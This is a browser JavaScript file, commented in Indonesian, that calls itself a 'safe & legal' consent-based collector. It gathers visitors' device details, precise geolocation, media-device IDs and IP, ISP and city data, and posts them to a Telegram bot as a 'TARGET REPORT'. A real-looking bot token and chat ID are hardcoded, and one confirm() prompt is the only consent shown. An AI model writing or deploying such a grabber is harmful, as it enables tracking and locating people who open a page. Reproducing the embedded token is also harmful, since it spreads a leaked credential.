/* =========================================================
   Full Consent-Based Client Info Collector (safe & legal)
   ========================================================= */

/* ========== CONFIG ========== */
// Sudah diisi otomatis sama yang lu kasih
const TELEGRAM_BOT_TOKEN = "8014256125:AAEDobcFNMsuT7PQhx_F-wt51sdE3_3eIas";
const TELEGRAM_CHAT_ID   = "7546061184";

/* ========== HELPERS ========== */
function safeJsonStringify(obj) {
  try { return JSON.stringify(obj, null, 2); }
  catch(e){ return String(obj); }
}
function nowIso(){ return new Date().toISOString(); }
function shortLog(msg){ console.log(`[collector] ${msg}`); }

/* ========== PRIMARY COLLECTOR ========== */
async function collectClientData({ askMediaDevices = false } = {}) {
  const out = { meta:{ collected_at: nowIso(), consent: true } };

  // 1) Basic navigator info
  out.navigator = {
    userAgent: navigator.userAgent || "n/a",
    platform: navigator.platform || "n/a",
    language: navigator.language || "n/a",
    cookieEnabled: !!navigator.cookieEnabled,
    online: navigator.onLine ? "online" : "offline"
  };

  // 2) Screen & viewport
  try {
    out.screen = {
      width: window.screen?.width || null,
      height: window.screen?.height || null,
      availWidth: window.screen?.availWidth || null,
      availHeight: window.screen?.availHeight || null,
      innerWidth: window.innerWidth,
      innerHeight: window.innerHeight,
      colorDepth: window.screen?.colorDepth || null,
      pixelDepth: window.screen?.pixelDepth || null
    };
  } catch(err){ out.screen = { error: String(err) }; }

  // 3) Battery (if supported)
  try {
    if('getBattery' in navigator) {
      const bat = await navigator.getBattery();
      out.battery = {
        level: Math.round((bat.level || 0) * 100) + '%',
        charging: !!bat.charging,
        chargingTime: bat.chargingTime,
        dischargingTime: bat.dischargingTime
      };
    } else out.battery = { supported: false };
  } catch(err){ out.battery = { error: String(err) }; }

  // 4) Memory & CPU cores
  try {
    out.hardware = {
      deviceMemoryGB: navigator.deviceMemory || 'n/a',
      logicalProcessors: navigator.hardwareConcurrency || 'n/a'
    };
  } catch(err){ out.hardware = { error: String(err) }; }

  // 5) Network Information API
  try {
    const conn = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
    if(conn) {
      out.connection = {
        effectiveType: conn.effectiveType || null,
        downlinkMbps: conn.downlink || null,
        rttMs: conn.rtt || null,
        type: conn.type || null,
        saveData: !!conn.saveData
      };
    } else out.connection = { supported: false };
  } catch(err){ out.connection = { error: String(err) }; }

  // 6) Geolocation (with user consent)
  out.geolocation = { allowed:false };
  if('geolocation' in navigator) {
    out.geolocation = await new Promise(resolve => {
      const opts = { enableHighAccuracy:false, maximumAge:60000, timeout:10000 };
      navigator.geolocation.getCurrentPosition(pos => {
        resolve({
          allowed: true,
          latitude: pos.coords.latitude,
          longitude: pos.coords.longitude,
          accuracy_m: pos.coords.accuracy,
          altitude: pos.coords.altitude,
          heading: pos.coords.heading,
          speed: pos.coords.speed
        });
      }, err => {
        resolve({ allowed: false, error: err && err.message ? err.message : String(err) });
      }, opts);
    });
  } else {
    out.geolocation = { supported:false };
  }

  // 7) Media devices (optional)
  if(askMediaDevices && navigator.mediaDevices && navigator.mediaDevices.enumerateDevices) {
    try {
      const devices = await navigator.mediaDevices.enumerateDevices();
      out.mediaDevices = devices.map(d => ({
        kind: d.kind,
        label: d.label || 'hidden/unavailable',
        deviceId: d.deviceId,
        groupId: d.groupId
      }));
    } catch(err){
      out.mediaDevices = { error: String(err) };
    }
  } else {
    out.mediaDevices = { supported: !!(navigator.mediaDevices && navigator.mediaDevices.enumerateDevices) };
  }

  // 8) IP / ISP / ASN via ipapi
  try {
    const resp = await fetch('https://ipapi.co/json/');
    if(resp.ok) {
      const ipInfo = await resp.json();
      out.ipapi = {
        ip: ipInfo.ip || null,
        city: ipInfo.city || null,
        region: ipInfo.region || null,
        region_code: ipInfo.region_code || null,
        country: ipInfo.country || null,
        country_name: ipInfo.country_name || null,
        postal: ipInfo.postal || null,
        latitude: ipInfo.latitude || ipInfo.lat || null,
        longitude: ipInfo.longitude || ipInfo.lon || null,
        org: ipInfo.org || null,
        asn: ipInfo.asn || ipInfo.asn_org || ipInfo.asn_code || null,
        timezone: ipInfo.timezone || null,
        utc_offset: ipInfo.utc_offset || null,
        currency: ipInfo.currency || null
      };
    } else {
      out.ipapi = { error: `ipapi status ${resp.status}` };
    }
  } catch(err) {
    out.ipapi = { error: String(err) };
  }

  return out;
}

/* ========== TELEGRAM SENDER ========== */
async function sendReportToTelegram(reportObject) {
  const safeText = safeJsonStringify(reportObject);
  const payload = {
    chat_id: TELEGRAM_CHAT_ID,
    text: `<b>TARGET REPORT</b>\n<pre>${escapeHtml(safeText)}</pre>`,
    parse_mode: 'HTML'
  };

  const url = `https://api.telegram.org/bot${encodeURIComponent(TELEGRAM_BOT_TOKEN)}/sendMessage`;

  const resp = await fetch(url, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(payload)
  });

  const j = await resp.json();
  if(!j.ok) throw new Error('Telegram API error: ' + (j.description || JSON.stringify(j)));
  return j.result;
}

/* Escape untuk teks HTML di <pre> */
function escapeHtml(str){
  return String(str).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');
}

/* ========== MAIN FLOW ========== */
async function runFullConsentFlow({ askMedia = false } = {}) {
  const consent = confirm(
    'Klik OK untuk mengizinkan pengumpulan data perangkat dan mengirim ke Telegram.'
  );
  if(!consent) {
    alert("Operasi dibatalkan oleh user.");
    return;
  }

  const collected = await collectClientData({ askMediaDevices: askMedia });
  console.log('Collected Data Preview:', collected);

  try {
    const result = await sendReportToTelegram(collected);
    alert('Data terkirim ke Telegram! Message ID: ' + (result.message_id || 'n/a'));
  } catch(err) {
    alert('Gagal mengirim ke Telegram: ' + err.message);
  }
}

/* Binding tombol di halaman */
document.addEventListener('DOMContentLoaded', () => {
  const btn = document.getElementById('collectBtn');
  if(btn) btn.addEventListener('click', () => runFullConsentFlow({askMedia:true}));
});